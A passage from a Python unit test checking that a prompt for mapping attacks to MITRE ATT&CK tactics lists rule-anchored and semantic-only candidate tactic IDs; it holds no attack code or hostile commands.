            basket=basket,
            confirmed_ids=["p1"],
            attack_summary="exec",
            draft_tactics=[],
            pid_to_clusters={"p1": ["C001"]},
        )
        user_txt = msgs[1]["content"]
        self.assertIn("Rule-anchored candidate tactics: ['TA0002']", user_txt)
        self.assertIn("Semantic-only candidate tactics (require strict direct evidence to accept): ['TA0005']", user_txt)


if __name__ == "__main__":
    unittest.main()
